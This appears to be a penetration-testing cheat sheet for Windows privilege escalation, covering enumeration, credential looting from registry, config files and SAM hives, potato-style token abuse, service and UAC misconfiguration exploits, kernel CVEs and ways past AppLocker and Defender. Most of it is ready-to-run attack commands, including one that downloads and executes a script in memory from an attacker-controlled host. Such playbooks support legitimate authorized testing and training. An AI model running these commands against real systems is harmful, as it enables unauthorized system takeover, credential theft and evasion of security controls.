# Windows privilege escalation — checklist in the order that pays

> **What is going on.** Windows decides by the *token* attached to your process: user, groups, privileges, integrity level. Escalation means getting a better token — by making a SYSTEM service run your program, by using a privilege already on your token (`SeImpersonate`, `SeBackup`), or by finding an administrator's stored password. Background: [00-concepts.md §5](00-concepts.md#5-windows-permission-model--why-each-privesc-works).

Domain-joined host → after local admin continue in [AD/05-lateral-movement-and-dumping.md](../../AD/01-cheatsheets/05-lateral-movement-and-dumping.md).

## 1. First two minutes

```powershell
whoami /all                      # privileges + groups: half of all boxes end here
systeminfo                       # OS build, hotfixes, domain
net user;  net user %USERNAME%;  net localgroup;  net localgroup administrators
ipconfig /all;  route print;  netstat -ano | findstr LISTENING      # 127.0.0.1-only ports → forward them
tasklist /svc;  Get-Process;  wmic product get name,version 2>$null
Get-ChildItem 'C:\Program Files','C:\Program Files (x86)',C:\ -Force | select FullName      # non-default software = the path
$ExecutionContext.SessionState.LanguageMode;  Get-MpComputerStatus | select RealTimeProtectionEnabled
```

## 2. Loot before exploits

```powershell
cmdkey /list                                                                 # → runas /savecred /user:DOM\admin cmd.exe
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>$null | findstr /i "DefaultUserName DefaultPassword AutoAdminLogon"
reg query HKLM /f password /t REG_SZ /s 2>$null | findstr /i password;   reg query HKCU /f password /t REG_SZ /s
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s;  reg query HKCU\Software\ORL\WinVNC3\Password;  reg query HKLM\SOFTWARE\RealVNC\WinVNC4 /v password
dir /s /b C:\unattend.xml C:\Windows\Panther\Unattend*.xml C:\Windows\sysprep\*.xml C:\Windows\System32\sysprep\*.xml 2>nul
findstr /spin /c:"password" C:\inetpub\*.config C:\xampp\*.ini C:\Users\*.txt C:\Users\*.xml C:\Users\*.ini 2>nul
Get-ChildItem C:\Users -Recurse -Force -Include *.kdbx,*.ppk,id_rsa*,*.pfx,*.rdp,*.vnc,*.config,*.ps1,*.bat,*.txt,*.xml,*.zip -ErrorAction SilentlyContinue | select FullName
Get-ChildItem C:\ -Recurse -Force -Include SAM,SYSTEM,*.bak,ntds.dit -ErrorAction SilentlyContinue 2>$null | select FullName      # backup copies of hives
dir C:\Windows\Repair, C:\Windows\System32\config\RegBack 2>$null
netsh wlan show profile name=* key=clear 2>$null
```

IIS: `C:\inetpub\wwwroot\web.config`, `%windir%\System32\inetsrv\config\applicationHost.config` (app pool passwords).
Browser / DPAPI / credential files: `dir /a C:\Users\*\AppData\Local\Microsoft\Credentials` → mimikatz `dpapi::cred` or the AD dumping sheet.

## 3. Token privileges (`whoami /priv`)

| Privilege (state does not matter: *Disabled* can be enabled) | Abuse |
|---|---|
| **SeImpersonate** / **SeAssignPrimaryToken** (IIS, MSSQL, any service account) | potato → SYSTEM: `GodPotato -cmd "cmd /c whoami"` (2012–2022), `PrintSpoofer.exe -i -c cmd` (2016/2019/10), `JuicyPotatoNG`, `SweetPotato`, `RoguePotato`; old (≤ 2016/1803) `JuicyPotato -t * -p cmd.exe -l 1337 -c {CLSID}` |
| **SeBackup** (+ SeRestore) | `reg save hklm\sam sam` + `hklm\system` → secretsdump; on a DC: `diskshadow` script + `robocopy /b` → `ntds.dit` |
| **SeRestore** | write any file: replace a service binary / `utilman.exe` |
| **SeTakeOwnership** | `takeown /f file` + `icacls file /grant user:F` → same |
| **SeDebug** | dump LSASS; migrate into a SYSTEM process (`psgetsys.ps1`) |
| **SeLoadDriver** | load a vulnerable signed driver (Capcom.sys) |
| **SeManageVolume** | `SeManageVolumeExploit` → full control of `C:\` → DLL plant |
| **SeMachineAccount / SeEnableDelegation** | AD delegation paths |

A service account that lost its privileges (`LOCAL SERVICE`/`NETWORK SERVICE` without SeImpersonate) → `FullPowers.exe` restores them.

## 4. Services

```powershell
Get-CimInstance Win32_Service | ? { $_.PathName -notmatch 'C:\\Windows' } | select Name,StartName,StartMode,State,PathName
wmic service get name,pathname,startname,startmode | findstr /i /v "C:\Windows\\"
sc.exe qc <svc>;  sc.exe sdshow <svc>;  icacls "C:\path\to\service.exe"
.\accesschk.exe /accepteula -uwcqv "Authenticated Users" *      # services you may reconfigure
```

| Finding | Exploit |
|---|---|
| You can change the config (`SERVICE_CHANGE_CONFIG` / `SERVICE_ALL_ACCESS`) | `sc.exe config svc binPath= "cmd /c net localgroup administrators user /add"` → `sc.exe stop svc; sc.exe start svc` |
| Binary or its folder is writable (`icacls` shows `(F)`/`(M)`/`(W)` for you, Users, Everyone, Authenticated Users) | replace the exe (keep a backup), restart the service or reboot (`shutdown /r /t 0` needs SeShutdown) |
| **Unquoted path** with spaces and a writable parent (`C:\Program Files\My App\svc.exe`) | drop `C:\Program Files\My.exe` |
| Missing DLL in a writable PATH directory (Procmon "NAME NOT FOUND") | DLL hijack: `msfvenom … -f dll` named as the missing one |
| Registry key of the service writable (`HKLM\SYSTEM\CurrentControlSet\Services\svc`) | `reg add … /v ImagePath /d "C:\Temp\s.exe" /f` |
| Cannot restart it | check `sc.exe sdshow` for start/stop rights, `StartMode Auto` + reboot, or wait for a scheduled restart |

## 5. Other classic misconfigurations

```powershell
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated      # both = 1 → msiexec /quiet /qn /i s.msi
schtasks /query /fo LIST /v | findstr /i "TaskName Run As User Task To Run"                 # tasks as SYSTEM running a writable file
Get-ScheduledTask | ? { $_.Principal.UserId -match 'SYSTEM|Admin' } | select TaskName,@{n='Run';e={$_.Actions.Execute}}
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run;  icacls "<autorun binary>"   # writable autorun → wait for an admin logon
icacls C:\ ; echo $env:PATH                                                                  # writable dir in the system PATH → DLL hijack
net localgroup "Remote Management Users"; net localgroup "Backup Operators"; net localgroup "Hyper-V Administrators"
```

- **Stored creds**: `runas /savecred /user:administrator "cmd /c C:\Temp\s.exe"`.
- **UAC bypass** (you are in Administrators but at medium integrity: `whoami /groups` shows *Medium Mandatory Level*): `fodhelper.exe` registry hijack (`HKCU\Software\Classes\ms-settings\shell\open\command`), `eventvwr`, `ComputerDefaults`; or simply use a network logon (`psexec.py`, `evil-winrm`) which gets the full token for RID-500/domain admins.
- **Local groups**: Backup Operators (hives), Server Operators (services), DnsAdmins, Event Log Readers (creds in 4688 command lines), Hyper-V Administrators, `docker-users`.
- **Running apps as SYSTEM with a GUI or local port**: installers, updaters, management agents, internal web consoles → forward and exploit.
- **Scheduled script in a writable folder**, backup jobs that follow junctions/symlinks, `C:\Windows\Tasks` writable files.
- **WSL**: `wsl whoami`, `bash.exe` → root inside WSL can read the Windows filesystem under `/mnt/c`.
- **LAPS / gMSA / domain paths**: if domain-joined, run the AD enumeration as this user and as the machine account.

## 6. Kernel / OS exploits by build (check `systeminfo`)

| Bug | Affected (roughly) |
|---|---|
| MS16-032 (secondary logon) | 7 – 10 / 2008 – 2012 R2, ≥ 2 CPUs |
| MS16-075 / Rotten-Juicy potato | up to Server 2016 / Win10 1803 |
| PrintNightmare CVE-2021-1675/34527 | spooler running, before July 2021 patches |
| HiveNightmare / SeriousSAM CVE-2021-36934 | Win10 1809 – 21H1: SAM readable from shadow copies as a user |
| CVE-2019-1388 (UAC certificate dialog) | 7 – 10 1903, GUI access |
| KrbRelayUp | domain-joined, LDAP signing not enforced → local SYSTEM |
| CVE-2023-28252 (CLFS), CVE-2024-30088, CVE-2024-26229 (csc.sys), CVE-2024-35250 (ks.sys), CVE-2024-38193 (afd.sys) | Win10/11 / 2016–2022 before the matching patch month |
| MS10-059, MS11-046, MS15-051, MS14-058 | XP / 7 / 2003 / 2008 era |
| EternalBlue MS17-010 (remote, SYSTEM) | 7 / 2008 R2 / unpatched ≤ 2016 |

Ranges are from memory: paste `systeminfo` into `wes.py` (Windows Exploit Suggester NG) or search `<build number> local privilege escalation`.

## 7. Automation and getting past basic defences

- `winPEASx64.exe` (colour: `reg add HKCU\Console /v VirtualTerminalLevel /t REG_DWORD /d 1`), `PowerUp.ps1` → `Invoke-AllChecks`, `Seatbelt.exe -group=all`, `PrivescCheck.ps1`, `SharpUp.exe audit`. None is stored in this repo.
- Execution policy: `powershell -ep bypass` · load in memory: `IEX(New-Object Net.WebClient).DownloadString('http://ME/PowerUp.ps1')`.
- AppLocker default rules allow `C:\Windows\Tasks`, `C:\Windows\Temp`, `C:\Windows\System32\spool\drivers\color`; `Get-AppLockerPolicy -Effective | select -Expand RuleCollections`.
- Constrained Language Mode: PowerShell v2 (`powershell -version 2`), or run a compiled binary from an allowed path.
- Defender on: prefer built-ins (`reg save`, `comsvcs.dll`, `sc`, `schtasks`), netcat-free shells (ConPtyShell, plain PowerShell), or check exclusions: `reg query "HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths"`.

Reference: [windows privesc skill](../02-reference/codex-skills/windows-privilege-escalation/SKILL.md) · [token impersonation](../02-reference/codex-skills/windows-token-impersonation/SKILL.md) · [DLL hijacking](../02-reference/codex-skills/dll-hijacking-privesc/SKILL.md).
